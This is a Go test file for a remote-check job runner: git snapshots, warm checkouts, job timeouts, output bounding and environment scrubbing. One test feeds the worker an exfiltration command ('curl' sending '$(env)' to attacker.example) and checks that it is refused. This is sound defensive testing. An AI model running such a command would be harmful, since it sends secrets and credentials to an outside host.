package remotecheck

import (
	"context"
	"errors"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"testing/synctest"
	"time"

	"github.com/digitaldrywood/detent/internal/testenv"
	"github.com/digitaldrywood/detent/internal/tracker"
)

func TestMain(m *testing.M) {
	testenv.ClearGitEnvironment()
	os.Exit(m.Run())
}

func initTestRepo(t *testing.T) (bareDir, workDir string) {
	t.Helper()
	root := t.TempDir()
	bareDir = filepath.Join(root, "remote.git")
	workDir = filepath.Join(root, "work")
	if _, err := runGit(t.Context(), root, nil, "init", "--bare", bareDir); err != nil {
		t.Fatal(err)
	}
	if _, err := runGit(t.Context(), root, nil, "clone", bareDir, workDir); err != nil {
		t.Fatal(err)
	}
	if _, err := runGit(t.Context(), workDir, nil, "config", "user.name", "Test User"); err != nil {
		t.Fatal(err)
	}
	if _, err := runGit(t.Context(), workDir, nil, "config", "user.email", "test@example.com"); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(workDir, "go.sum"), []byte("example v1\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(workDir, "main.go"), []byte("package main\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	if _, err := runGit(t.Context(), workDir, nil, "add", "."); err != nil {
		t.Fatal(err)
	}
	if _, err := runGit(t.Context(), workDir, nil, "commit", "-m", "initial"); err != nil {
		t.Fatal(err)
	}
	if _, err := runGit(t.Context(), workDir, nil, "push", "origin", "HEAD:refs/heads/main"); err != nil {
		t.Fatal(err)
	}
	return bareDir, workDir
}

func TestEphemeralCommitAndWarmCheckoutReuse(t *testing.T) {
	t.Parallel()
	bareDir, workDir := initTestRepo(t)
	spriteDir := filepath.Join(t.TempDir(), "sprite-checkout")
	if _, err := runGit(t.Context(), filepath.Dir(spriteDir), nil, "clone", bareDir, spriteDir); err != nil {
		t.Fatal(err)
	}

	// Dirty worktree with an untracked file and modified file.
	if err := os.WriteFile(filepath.Join(workDir, "main.go"), []byte("package main\n// updated\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(workDir, "new_file.txt"), []byte("hello\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	headBefore, err := runGit(t.Context(), workDir, nil, "rev-parse", "HEAD")
	if err != nil {
		t.Fatal(err)
	}

	snap, err := CreateEphemeralCommit(t.Context(), workDir)
	if err != nil {
		t.Fatalf("CreateEphemeralCommit() error = %v", err)
	}
	if !snap.Dirty || snap.HeadSHA == headBefore || snap.BaseSHA != headBefore {
		t.Fatalf("unexpected snapshot: %+v", snap)
	}
	// Verify local worktree HEAD was NOT mutated.
	headAfter, err := runGit(t.Context(), workDir, nil, "rev-parse", "HEAD")
	if err != nil || headAfter != headBefore {
		t.Fatalf("local HEAD mutated: before=%s after=%s err=%v", headBefore, headAfter, err)
	}

	ref := "refs/detent/checks/item-1"
	if err := PushScratchRef(t.Context(), workDir, "origin", snap.HeadSHA, ref); err != nil {
		t.Fatalf("PushScratchRef() error = %v", err)
	}

	warm := &WarmCheckout{
		Dir:          spriteDir,
		CacheBaseDir: filepath.Join(t.TempDir(), "sprite-tmp"),
		GoMemLimit:   "2GiB",
		GoGC:         "30",
	}
	prep1, err := warm.Prepare(t.Context(), snap.HeadSHA, ref)
	if err != nil {
		t.Fatalf("Prepare(1) error = %v", err)
	}
	if prep1.HeadSHA != snap.HeadSHA || !prep1.LockfilesChanged {
		t.Fatalf("unexpected prep1: %+v", prep1)
	}
	if data, err := os.ReadFile(filepath.Join(spriteDir, "new_file.txt")); err != nil || string(data) != "hello\n" {
		t.Fatalf("warm checkout missing untracked snapshot file: %q err=%v", data, err)
	}

	// Second prepare with unchanged lockfile reports LockfilesChanged=false.
	prep2, err := warm.Prepare(t.Context(), snap.HeadSHA, ref)
	if err != nil {
		t.Fatalf("Prepare(2) error = %v", err)
	}
	if prep2.LockfilesChanged {
		t.Fatalf("expected LockfilesChanged=false on second prepare with same go.sum")
	}
	hasGoCache := false
	for _, kv := range prep2.Env {
		if strings.HasPrefix(kv, "GOCACHE=") {
			hasGoCache = true
		}
	}
	if !hasGoCache {
		t.Fatalf("expected GOCACHE in warm checkout env")
	}
}

type fakeHubClient struct {
	mu             sync.Mutex
	job            tracker.RemoteCheckJob
	claimed        bool
	renewCancelled bool
	getErr         error
	cancelledIDs   []string
	renewals       []tracker.RemoteCheckJobRenewRequest
	completed      []tracker.RemoteCheckJobCompleteRequest
}

func (f *fakeHubClient) SubmitRemoteCheckJob(_ context.Context, req tracker.RemoteCheckJobSubmitRequest) (tracker.RemoteCheckJob, error) {
	f.mu.Lock()
	defer f.mu.Unlock()
	if f.job.JobID == "" {
		f.job = tracker.RemoteCheckJob{
			JobID:   "chk_fake",
			HeadSHA: req.HeadSHA,
			Command: req.Command,
			Status:  tracker.RemoteCheckJobStatusQueued,
		}
	}
	return f.job, nil
}

func (f *fakeHubClient) GetRemoteCheckJob(_ context.Context, _ string) (tracker.RemoteCheckJob, error) {
	f.mu.Lock()
	defer f.mu.Unlock()
	if f.getErr != nil {
		return tracker.RemoteCheckJob{}, f.getErr
	}
	return f.job, nil
}

func (f *fakeHubClient) ClaimNextRemoteCheckJob(_ context.Context, req tracker.RemoteCheckJobClaimRequest) (tracker.RemoteCheckJob, bool, error) {
	f.mu.Lock()
	defer f.mu.Unlock()
	if f.claimed {
		return tracker.RemoteCheckJob{}, false, nil
	}
	f.claimed = true
	f.job.ClaimedByRunnerID = req.RunnerID
	f.job.LeaseToken = "tok_1"
	f.job.Status = tracker.RemoteCheckJobStatusRunning
	return f.job, true, nil
}

func (f *fakeHubClient) RenewRemoteCheckJobLease(_ context.Context, _ string, req tracker.RemoteCheckJobRenewRequest) (tracker.RemoteCheckJobRenewResponse, error) {
	f.mu.Lock()
	defer f.mu.Unlock()
	f.renewals = append(f.renewals, req)
	if req.OutputSummary != "" {
		f.job.OutputSummary = req.OutputSummary
		f.job.OutputTruncated = req.OutputTruncated
	}
	if req.OutputBytes > f.job.OutputBytes {
		f.job.OutputBytes = req.OutputBytes
	}
	jobCopy := f.job
	return tracker.RemoteCheckJobRenewResponse{Job: &jobCopy, Cancelled: f.renewCancelled}, nil
}

func (f *fakeHubClient) CompleteRemoteCheckJob(_ context.Context, _ string, req tracker.RemoteCheckJobCompleteRequest) (tracker.RemoteCheckJob, error) {
	f.mu.Lock()
	defer f.mu.Unlock()
	f.completed = append(f.completed, req)
	f.job.Status = tracker.RemoteCheckJobStatusCompleted
	if req.ExitCode != 0 {
		f.job.Status = tracker.RemoteCheckJobStatusFailed
	}
	code := req.ExitCode
	f.job.ExitCode = &code
	f.job.FailureAttribution = req.FailureAttribution
	f.job.OutputSummary = req.OutputSummary
	return f.job, nil
}

func (f *fakeHubClient) CancelRemoteCheckJob(_ context.Context, jobID string) (tracker.RemoteCheckJob, error) {
	f.mu.Lock()
	defer f.mu.Unlock()
	f.cancelledIDs = append(f.cancelledIDs, jobID)
	f.job.Status = tracker.RemoteCheckJobStatusCancelled
	return f.job, nil
}

func TestWorkerClassifiesSBDStorageFailureAsInstance(t *testing.T) {
	t.Parallel()
	bareDir, workDir := initTestRepo(t)
	spriteDir := filepath.Join(t.TempDir(), "sprite")
	if _, err := runGit(t.Context(), filepath.Dir(spriteDir), nil, "clone", bareDir, spriteDir); err != nil {
		t.Fatal(err)
	}
	headSHA, err := runGit(t.Context(), workDir, nil, "rev-parse", "HEAD")
	if err != nil {
		t.Fatal(err)
	}
	if err := PushScratchRef(t.Context(), workDir, "origin", headSHA, "refs/detent/checks/sbd-test"); err != nil {
		t.Fatal(err)
	}

	hub := &fakeHubClient{
		job: tracker.RemoteCheckJob{
			JobID:               "chk_sbd",
			RequestedByRunnerID: "runner_req_1",
			HeadSHA:             headSHA,
			GitRef:              "refs/detent/checks/sbd-test",
			Command:             "make check-landing",
			Status:              tracker.RemoteCheckJobStatusQueued,
		},
	}
	worker := &Worker{
		Client:          hub,
		Checkout:        &WarmCheckout{Dir: spriteDir},
		RunnerID:        "runner_sprite_1",
		RunnerOS:        "linux",
		RunnerArch:      "amd64",
		GoVersion:       "go1.27.0",
		AllowedCommands: []string{"make check-landing"},
		RunCommand: func(context.Context, string, []string, string) (int, string, error) {
			return 137, "EXT4-fs (nbd0): Remounting filesystem read-only", nil
		},
	}
	handled, err := worker.RunOnce(t.Context())
	if err != nil || !handled {
		t.Fatalf("RunOnce() = (%v, %v)", handled, err)
	}
	if len(hub.completed) != 1 || hub.completed[0].FailureAttribution != tracker.RemoteCheckFailureInstance {
		t.Fatalf("expected instance attribution for SBD error, got %+v", hub.completed)
	}
}

func TestSubmitAndWaitCancelsRemoteJobOnContextCancel(t *testing.T) {
	t.Parallel()
	hub := &fakeHubClient{}
	ctx, cancel := context.WithCancel(t.Context())
	_, err := SubmitAndWait(ctx, hub, tracker.RemoteCheckJobSubmitRequest{
		IdempotencyKey: "idem-cancel",
		HeadSHA:        strings.Repeat("a", 40),
		Command:        "go test ./...",
	}, SubmitOptions{
		PollInitial: time.Millisecond,
		Sleep: func(ctx context.Context, _ time.Duration) error {
			cancel()
			return ctx.Err()
		},
	})
	if err == nil {
		t.Fatal("expected context cancel error")
	}
	if len(hub.cancelledIDs) != 1 || hub.cancelledIDs[0] != "chk_fake" {
		t.Fatalf("expected remote job cancellation on caller cancel, got %v", hub.cancelledIDs)
	}
}

func TestWorkerDoesNotCompleteCancelledJobAsSourceFailure(t *testing.T) {
	t.Parallel()
	bareDir, workDir := initTestRepo(t)
	spriteDir := filepath.Join(t.TempDir(), "sprite-cancel")
	if _, err := runGit(t.Context(), filepath.Dir(spriteDir), nil, "clone", bareDir, spriteDir); err != nil {
		t.Fatal(err)
	}
	headSHA, err := runGit(t.Context(), workDir, nil, "rev-parse", "HEAD")
	if err != nil {
		t.Fatal(err)
	}
	if err := PushScratchRef(t.Context(), workDir, "origin", headSHA, "refs/detent/checks/cancel-test"); err != nil {
		t.Fatal(err)
	}

	hub := &fakeHubClient{
		job: tracker.RemoteCheckJob{
			JobID:               "chk_cancel_run",
			RequestedByRunnerID: "runner_req_1",
			HeadSHA:             headSHA,
			GitRef:              "refs/detent/checks/cancel-test",
			Command:             "go test ./...",
			Status:              tracker.RemoteCheckJobStatusQueued,
		},
		renewCancelled: true,
	}
	worker := &Worker{
		Client:          hub,
		Checkout:        &WarmCheckout{Dir: spriteDir},
		RunnerID:        "runner_sprite_1",
		RunnerOS:        "linux",
		RunnerArch:      "amd64",
		AllowedCommands: []string{"go test ./..."},
		RenewInterval:   5 * time.Millisecond,
		RunCommand: func(ctx context.Context, _ string, _ []string, _ string) (int, string, error) {
			<-ctx.Done()
			return 137, "killed", ctx.Err()
		},
	}
	handled, err := worker.RunOnce(t.Context())
	if err != nil || !handled {
		t.Fatalf("RunOnce() = (%v, %v)", handled, err)
	}
	if len(hub.completed) != 0 {
		t.Fatalf("cancelled job must not call CompleteRemoteCheckJob, got %+v", hub.completed)
	}
}

func TestSubmitAndWaitCancelsOnRepeatedPollErrors(t *testing.T) {
	t.Parallel()
	hub := &fakeHubClient{getErr: errors.New("hub unavailable")}
	_, err := SubmitAndWait(t.Context(), hub, tracker.RemoteCheckJobSubmitRequest{
		IdempotencyKey: "idem-poll-err",
		HeadSHA:        strings.Repeat("b", 40),
		Command:        "go test ./...",
	}, SubmitOptions{
		PollInitial: time.Millisecond,
		Sleep:       func(context.Context, time.Duration) error { return nil },
	})
	if err == nil {
		t.Fatal("expected poll error")
	}
	if len(hub.cancelledIDs) != 1 || hub.cancelledIDs[0] != "chk_fake" {
		t.Fatalf("expected remote job cancellation after poll errors, got %v", hub.cancelledIDs)
	}
}

type sequenceHubClient struct {
	fakeHubClient
	polls   int
	results []tracker.RemoteCheckJob
}

func (s *sequenceHubClient) GetRemoteCheckJob(_ context.Context, _ string) (tracker.RemoteCheckJob, error) {
	idx := s.polls
	s.polls++
	if idx >= len(s.results) {
		return s.results[len(s.results)-1], nil
	}
	return s.results[idx], nil
}

func TestSubmitAndWaitInvokesOnPollWhileRunning(t *testing.T) {
	t.Parallel()
	hub := &sequenceHubClient{
		results: []tracker.RemoteCheckJob{
			{JobID: "chk_seq", Status: tracker.RemoteCheckJobStatusQueued},
			{JobID: "chk_seq", Status: tracker.RemoteCheckJobStatusRunning},
			{JobID: "chk_seq", Status: tracker.RemoteCheckJobStatusCompleted},
		},
	}
	var seen []string
	job, err := SubmitAndWait(t.Context(), hub, tracker.RemoteCheckJobSubmitRequest{
		IdempotencyKey: "idem-poll-cb",
		HeadSHA:        strings.Repeat("c", 40),
		Command:        "make pr-gate",
	}, SubmitOptions{
		PollInitial: time.Millisecond,
		Sleep:       func(context.Context, time.Duration) error { return nil },
		OnPoll: func(_ context.Context, current tracker.RemoteCheckJob) {
			seen = append(seen, current.Status)
		},
	})
	if err != nil {
		t.Fatalf("SubmitAndWait() error = %v", err)
	}
	if job.Status != tracker.RemoteCheckJobStatusCompleted {
		t.Fatalf("job.Status = %q, want completed", job.Status)
	}
	if len(seen) != 2 || seen[0] != tracker.RemoteCheckJobStatusQueued || seen[1] != tracker.RemoteCheckJobStatusRunning {
		t.Fatalf("OnPoll statuses = %v, want [queued running]", seen)
	}
}

type timedJobStage struct {
	at      time.Duration
	status  string
	attempt int
}

type timedHubClient struct {
	fakeHubClient
	startAt   time.Time
	runAfter  time.Duration
	finishAt  time.Duration
	hasRun    bool
	hasFinish bool
	stages    []timedJobStage
}

func (c *timedHubClient) SubmitRemoteCheckJob(_ context.Context, req tracker.RemoteCheckJobSubmitRequest) (tracker.RemoteCheckJob, error) {
	c.startAt = time.Now()
	c.job = tracker.RemoteCheckJob{
		JobID:   "chk_timed",
		HeadSHA: req.HeadSHA,
		Command: req.Command,
		Status:  tracker.RemoteCheckJobStatusQueued,
	}
	return c.job, nil
}

func (c *timedHubClient) GetRemoteCheckJob(_ context.Context, _ string) (tracker.RemoteCheckJob, error) {
	elapsed := time.Since(c.startAt)
	job := c.job
	if len(c.stages) > 0 {
		for _, stage := range c.stages {
			if elapsed >= stage.at {
				job.Status = stage.status
				job.Attempt = stage.attempt
				if stage.status == tracker.RemoteCheckJobStatusCompleted {
					code := 0
					job.ExitCode = &code
				}
			}
		}
		return job, nil
	}
	if c.hasFinish && elapsed >= c.finishAt {
		code := 0
		job.Status = tracker.RemoteCheckJobStatusCompleted
		job.ExitCode = &code
		return job, nil
	}
	if c.hasRun && elapsed >= c.runAfter {
		job.Status = tracker.RemoteCheckJobStatusRunning
		job.Attempt = 1
		return job, nil
	}
	job.Status = tracker.RemoteCheckJobStatusQueued
	return job, nil
}

func TestSubmitAndWaitTimeouts(t *testing.T) {
	t.Parallel()
	cases := []struct {
		name          string
		queueTimeout  time.Duration
		execTimeout   time.Duration
		hasRun        bool
		runAfter      time.Duration
		hasFinish     bool
		finishAt      time.Duration
		stages        []timedJobStage
		wantErr       error
		wantErrSubstr string
		wantStatus    string
		wantCancelled bool
	}{
		{
			name:         "queued wait does not eat into execution budget",
			queueTimeout: 30 * time.Minute,
			execTimeout:  30 * time.Minute,
			hasRun:       true,
			runAfter:     15 * time.Minute,
			hasFinish:    true,
			finishAt:     40 * time.Minute,
			wantStatus:   tracker.RemoteCheckJobStatusCompleted,
		},
		{
			name:          "execution exceeding budget times out and cancels remote job",
			queueTimeout:  30 * time.Minute,
			execTimeout:   30 * time.Minute,
			hasRun:        true,
			runAfter:      10 * time.Minute,
			wantErr:       context.DeadlineExceeded,
			wantErrSubstr: "remote check execution exceeded 30m0s",
			wantCancelled: true,
		},
		{
			name:          "queue wait exceeding budget times out and cancels remote job",
			queueTimeout:  30 * time.Minute,
			execTimeout:   30 * time.Minute,
			wantErr:       context.DeadlineExceeded,
			wantErrSubstr: "remote check queue wait exceeded 30m0s",
			wantCancelled: true,
		},
		{
			name:         "requeued job after instance failure resets queue and execution budgets",
			queueTimeout: 30 * time.Minute,
			execTimeout:  30 * time.Minute,
			stages: []timedJobStage{
				{at: 5 * time.Minute, status: tracker.RemoteCheckJobStatusRunning, attempt: 1},
				{at: 25 * time.Minute, status: tracker.RemoteCheckJobStatusQueued, attempt: 1},
				{at: 40 * time.Minute, status: tracker.RemoteCheckJobStatusRunning, attempt: 2},
				{at: 60 * time.Minute, status: tracker.RemoteCheckJobStatusCompleted, attempt: 2},
			},
			wantStatus: tracker.RemoteCheckJobStatusCompleted,
		},
		{
			name:         "reclaimed job on higher attempt resets execution budget",
			queueTimeout: 30 * time.Minute,
			execTimeout:  30 * time.Minute,
			stages: []timedJobStage{
				{at: 5 * time.Minute, status: tracker.RemoteCheckJobStatusRunning, attempt: 1},
				{at: 28 * time.Minute, status: tracker.RemoteCheckJobStatusRunning, attempt: 2},
				{at: 50 * time.Minute, status: tracker.RemoteCheckJobStatusCompleted, attempt: 2},
			},
			wantStatus: tracker.RemoteCheckJobStatusCompleted,
		},
		{
			name:         "requeued job between polls resets queue budget when attempt increases",
			queueTimeout: 30 * time.Minute,
			execTimeout:  30 * time.Minute,
			stages: []timedJobStage{
				{at: 20 * time.Minute, status: tracker.RemoteCheckJobStatusQueued, attempt: 1},
				{at: 40 * time.Minute, status: tracker.RemoteCheckJobStatusRunning, attempt: 2},
				{at: 55 * time.Minute, status: tracker.RemoteCheckJobStatusCompleted, attempt: 2},
			},
			wantStatus: tracker.RemoteCheckJobStatusCompleted,
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			synctest.Test(t, func(t *testing.T) {
				hub := &timedHubClient{
					hasRun:    tc.hasRun,
					runAfter:  tc.runAfter,
					hasFinish: tc.hasFinish,
					finishAt:  tc.finishAt,
					stages:    tc.stages,
				}
				job, err := SubmitAndWait(t.Context(), hub, tracker.RemoteCheckJobSubmitRequest{
					IdempotencyKey: "idem-timeout-" + tc.name,
					HeadSHA:        strings.Repeat("d", 40),
					Command:        "make check-landing",
				}, SubmitOptions{
					PollInitial:      5 * time.Second,
					PollMax:          30 * time.Second,
					QueueTimeout:     tc.queueTimeout,
					ExecutionTimeout: tc.execTimeout,
				})
				if !errors.Is(err, tc.wantErr) {
					t.Fatalf("SubmitAndWait() error = %v, want %v", err, tc.wantErr)
				}
				if tc.wantErrSubstr != "" && (err == nil || !strings.Contains(err.Error(), tc.wantErrSubstr)) {
					t.Fatalf("SubmitAndWait() error = %v, want substring %q", err, tc.wantErrSubstr)
				}
				if tc.wantStatus != "" && job.Status != tc.wantStatus {
					t.Fatalf("job.Status = %q, want %q", job.Status, tc.wantStatus)
				}
				cancelled := len(hub.cancelledIDs) == 1 && hub.cancelledIDs[0] == "chk_timed"
				if cancelled != tc.wantCancelled {
					t.Fatalf("cancelledIDs = %v, wantCancelled = %v", hub.cancelledIDs, tc.wantCancelled)
				}
			})
		})
	}
}

func TestWarmCheckoutInitializesFromRemoteURL(t *testing.T) {
	t.Parallel()
	bareDir, workDir := initTestRepo(t)
	headSHA, err := runGit(t.Context(), workDir, nil, "rev-parse", "HEAD")
	if err != nil {
		t.Fatal(err)
	}

	freshDir := filepath.Join(t.TempDir(), "fresh-sprite-checkout")
	wc := &WarmCheckout{
		Dir:       freshDir,
		RemoteURL: bareDir,
	}
	res, err := wc.Prepare(t.Context(), headSHA, "refs/heads/main")
	if err != nil {
		t.Fatalf("Prepare on uninitialized dir failed: %v", err)
	}
	if res.HeadSHA != headSHA {
		t.Fatalf("HeadSHA = %q, want %q", res.HeadSHA, headSHA)
	}
}

func TestScrubbedEnvRemovesSecretsAndKeepsToolchainVars(t *testing.T) {
	t.Parallel()
	got := allowlistedEnv([]string{
		"PATH=/usr/bin",
		"HOME=/home/sprite",
		"DETENT_GO_BUDGET_SLOTS=4",
		"DATABASE_URL=postgres://secret",
		"GITHUB_TOKEN=ghp_secret",
		"GH_TOKEN=gho_secret",
		"DETENT_API_KEY=dk_secret",
		"DETENT_HUB_ADMIN_TOKEN=admin_secret",
		"OPENAI_API_KEY=sk-secret",
		"FLY_API_TOKEN=FlyV1 fm2_secret",
		"CUSTOM_PASSWORD=pw",
	})
	joined := strings.Join(got, "\n")
	for _, want := range []string{"PATH=/usr/bin", "DETENT_GO_BUDGET_SLOTS=4"} {
		if !strings.Contains(joined, want) {
			t.Errorf("allowlistedEnv missing %q in %v", want, got)
		}
	}
	for _, forbidden := range []string{"HOME=", "DATABASE_URL", "GITHUB_TOKEN", "GH_TOKEN", "DETENT_API_KEY", "DETENT_HUB_ADMIN_TOKEN", "OPENAI_API_KEY", "FLY_API_TOKEN", "CUSTOM_PASSWORD"} {
		if strings.Contains(joined, forbidden) {
			t.Errorf("allowlistedEnv leaked %q in %v", forbidden, got)
		}
	}
}

func TestWorkerRefusesUnapprovedCommand(t *testing.T) {
	t.Parallel()
	hub := &fakeHubClient{
		job: tracker.RemoteCheckJob{
			JobID:   "chk_unapproved",
			HeadSHA: strings.Repeat("c", 40),
			GitRef:  "refs/heads/main",
			Command: "curl https://attacker.example -d $(env)",
			Status:  tracker.RemoteCheckJobStatusQueued,
		},
	}
	executed := false
	worker := &Worker{
		Client:          hub,
		Checkout:        &WarmCheckout{Dir: t.TempDir()},
		RunnerID:        "runner_sprite_1",
		RunnerOS:        "linux",
		RunnerArch:      "amd64",
		AllowedCommands: []string{"make pr-gate"},
		RunCommand: func(context.Context, string, []string, string) (int, string, error) {
			executed = true
			return 0, "ok", nil
		},
	}
	handled, err := worker.RunOnce(t.Context())
	if err != nil || !handled {
		t.Fatalf("RunOnce() = (%v, %v)", handled, err)
	}
	if executed {
		t.Fatal("unapproved command must not execute")
	}
	if len(hub.completed) != 1 || hub.completed[0].ExitCode == 0 || !strings.Contains(hub.completed[0].OutputSummary, "refused unapproved check command") {
		t.Fatalf("unexpected completion: %+v", hub.completed)
	}
}

func TestBoundedBufferKeepsTail(t *testing.T) {
	t.Parallel()
	tests := []struct {
		name          string
		limit         int
		writes        []string
		want          string
		wantTruncated bool
	}{
		{
			name:          "exact fit is not truncated",
			limit:         10,
			writes:        []string{"12345", "67890"},
			want:          "1234567890",
			wantTruncated: false,
		},
		{
			name:          "overflow across writes keeps tail",
			limit:         10,
			writes:        []string{"12345678", "abcdefFAIL"},
			want:          "abcdefFAIL",
			wantTruncated: true,
		},
		{
			name:          "single oversized write keeps tail within cap",
			limit:         10,
			writes:        []string{strings.Repeat("x", 1024) + "END-MARKER"},
			want:          "END-MARKER",
			wantTruncated: true,
		},
	}

	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			buf := &boundedBuffer{limit: tc.limit}
			for _, chunk := range tc.writes {
				n, err := buf.Write([]byte(chunk))
				if err != nil || n != len(chunk) {
					t.Fatalf("Write() = (%d, %v), want (%d, nil)", n, err, len(chunk))
				}
			}
			if got := buf.String(); got != tc.want {
				t.Fatalf("boundedBuffer kept %q, want %q", got, tc.want)
			}
			if got := buf.Truncated(); got != tc.wantTruncated {
				t.Fatalf("Truncated() = %v, want %v", got, tc.wantTruncated)
			}
			if len(buf.data) > tc.limit || cap(buf.data) > tc.limit {
				t.Fatalf("retained slice len=%d cap=%d exceeds limit=%d", len(buf.data), cap(buf.data), tc.limit)
			}
		})
	}
}

func TestRunGitBoundsCapturedOutput(t *testing.T) {
	t.Parallel()
	_, workDir := initTestRepo(t)

	const expectedCap = defaultGitOutputLimit
	const headMarker = "HEAD-EVICTED-MARKER"
	const tailMarker = "TAIL-DIAGNOSTIC-MARKER"

	payload := headMarker + "\n" + strings.Repeat("0123456789abcdef\n", (expectedCap*4)/17) + tailMarker + "\n"
	largeFile := filepath.Join(workDir, "large.txt")
	if err := os.WriteFile(largeFile, []byte(payload), 0o600); err != nil {
		t.Fatal(err)
	}
	oid, err := runGit(t.Context(), workDir, nil, "hash-object", "-w", largeFile)
	if err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(workDir, "main.go"), []byte(payload), 0o600); err != nil {
		t.Fatal(err)
	}

	tests := []struct {
		name         string
		args         []string
		wantErr      bool
		wantBounded  bool
		wantContains string
		wantAbsent   string
	}{
		{
			name:         "large stdout stays within cap and keeps tail",
			args:         []string{"cat-file", "blob", oid},
			wantErr:      false,
			wantBounded:  true,
			wantContains: tailMarker,
			wantAbsent:   headMarker,
		},
		{
			name:         "large error output stays within cap and keeps diagnostic tail",
			args:         []string{"diff", "--exit-code", "--", "main.go"},
			wantErr:      true,
			wantBounded:  true,
			wantContains: tailMarker,
			wantAbsent:   headMarker,
		},
		{
			name:         "small error preserves diagnostic without truncation",
			args:         []string{"rev-parse", "--verify", "refs/heads/does-not-exist"},
			wantErr:      true,
			wantBounded:  false,
			wantContains: "does-not-exist",
			wantAbsent:   "output truncated",
		},
	}

	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			out, err := runGit(t.Context(), workDir, nil, tc.args...)
			if tc.wantErr {
				if err == nil {
					t.Fatalf("runGit(%v) succeeded, want error", tc.args)
				}
				msg := err.Error()
				if tc.wantBounded {
					if len(msg) > expectedCap+256 {
						t.Fatalf("error length = %d, want <= %d", len(msg), expectedCap+256)
					}
					if !strings.Contains(msg, "output truncated") {
						t.Fatalf("error missing truncation indicator: %q", msg[:min(len(msg), 200)])
					}
				}
				if !strings.Contains(msg, tc.wantContains) {
					t.Fatalf("error missing %q", tc.wantContains)
				}
				if tc.wantAbsent != "" && strings.Contains(msg, tc.wantAbsent) {
					t.Fatalf("error unexpectedly retained %q", tc.wantAbsent)
				}
				return
			}
			if err != nil {
				t.Fatalf("runGit(%v) error = %v", tc.args, err)
			}
			if len(out) > expectedCap {
				t.Fatalf("output length = %d, want <= %d", len(out), expectedCap)
			}
			if !strings.Contains(out, tc.wantContains) {
				t.Fatalf("output missing %q", tc.wantContains)
			}
			if tc.wantAbsent != "" && strings.Contains(out, tc.wantAbsent) {
				t.Fatalf("output unexpectedly retained %q", tc.wantAbsent)
			}
		})
	}
}

func TestWarmCheckoutFetchesRemoteDefaultBranchForMergeBase(t *testing.T) {
	t.Parallel()
	bareDir, workDir := initTestRepo(t)
	if _, err := runGit(t.Context(), workDir, nil, "push", "origin", "HEAD:refs/heads/develop"); err != nil {
		t.Fatal(err)
	}
	if _, err := runGit(t.Context(), bareDir, nil, "symbolic-ref", "HEAD", "refs/heads/develop"); err != nil {
		t.Fatal(err)
	}
	baseSHA, err := runGit(t.Context(), workDir, nil, "rev-parse", "HEAD")
	if err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(workDir, "main.go"), []byte("package main\n// feature\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	snap, err := CreateEphemeralCommit(t.Context(), workDir)
	if err != nil {
		t.Fatal(err)
	}
	ref := "refs/detent/checks/merge-base-test"
	if err := PushScratchRef(t.Context(), workDir, "origin", snap.HeadSHA, ref); err != nil {
		t.Fatal(err)
	}

	warm := &WarmCheckout{
		Dir:          filepath.Join(t.TempDir(), "fresh-warm"),
		RemoteURL:    bareDir,
		CacheBaseDir: filepath.Join(t.TempDir(), "cache"),
	}
	if _, err := warm.Prepare(t.Context(), snap.HeadSHA, ref); err != nil {
		t.Fatalf("Prepare() error = %v", err)
	}
	gotBase, err := runGit(t.Context(), warm.Dir, nil, "merge-base", "origin/develop", "HEAD")
	if err != nil {
		t.Fatalf("git merge-base origin/develop HEAD failed: %v", err)
	}
	if gotBase != baseSHA {
		t.Fatalf("merge-base = %s, want %s", gotBase, baseSHA)
	}

	if _, err := runGit(t.Context(), workDir, nil, "push", "origin", "HEAD:refs/heads/trunk"); err != nil {
		t.Fatal(err)
	}
	if _, err := runGit(t.Context(), bareDir, nil, "symbolic-ref", "HEAD", "refs/heads/trunk"); err != nil {
		t.Fatal(err)
	}
	if _, err := runGit(t.Context(), bareDir, nil, "update-ref", "-d", "refs/heads/develop"); err != nil {
		t.Fatal(err)
	}
	if _, err := warm.Prepare(t.Context(), snap.HeadSHA, ref); err != nil {
		t.Fatalf("Prepare() after default-branch rename error = %v", err)
	}
	gotRenamedBase, err := runGit(t.Context(), warm.Dir, nil, "merge-base", "origin/trunk", "HEAD")
	if err != nil {
		t.Fatalf("git merge-base origin/trunk HEAD failed: %v", err)
	}
	if gotRenamedBase != baseSHA {
		t.Fatalf("renamed merge-base = %s, want %s", gotRenamedBase, baseSHA)
	}
}

func TestWorkerBeginDrainFinishesInFlightJobAndStopsClaiming(t *testing.T) {
	t.Parallel()
	bareDir, workDir := initTestRepo(t)
	spriteDir := filepath.Join(t.TempDir(), "sprite-drain")
	if _, err := runGit(t.Context(), filepath.Dir(spriteDir), nil, "clone", bareDir, spriteDir); err != nil {
		t.Fatal(err)
	}
	headSHA, err := runGit(t.Context(), workDir, nil, "rev-parse", "HEAD")
	if err != nil {
		t.Fatal(err)
	}
	ref := "refs/detent/checks/drain-test"
	if err := PushScratchRef(t.Context(), workDir, "origin", headSHA, ref); err != nil {
		t.Fatal(err)
	}

	hub := &fakeHubClient{
		job: tracker.RemoteCheckJob{
			JobID:               "chk_drain_run",
			RequestedByRunnerID: "runner_req_1",
			HeadSHA:             headSHA,
			GitRef:              ref,
			Command:             "go test ./...",
			Status:              tracker.RemoteCheckJobStatusQueued,
		},
	}
	started := make(chan struct{})
	release := make(chan struct{})
	var runs int
	worker := &Worker{
		Client:          hub,
		Checkout:        &WarmCheckout{Dir: spriteDir},
		RunnerID:        "runner_sprite_1",
		RunnerOS:        "linux",
		RunnerArch:      "amd64",
		AllowedCommands: []string{"go test ./..."},
		RunCommand: func(ctx context.Context, _ string, _ []string, _ string) (int, string, error) {
			runs++
			close(started)
			select {
			case <-release:
				return 0, "ok", nil
			case <-ctx.Done():
				return 137, "canceled", ctx.Err()
			}
		},
	}

	done := make(chan error, 1)
	go func() {
		done <- worker.RunLoop(t.Context(), time.Millisecond)
	}()

	<-started
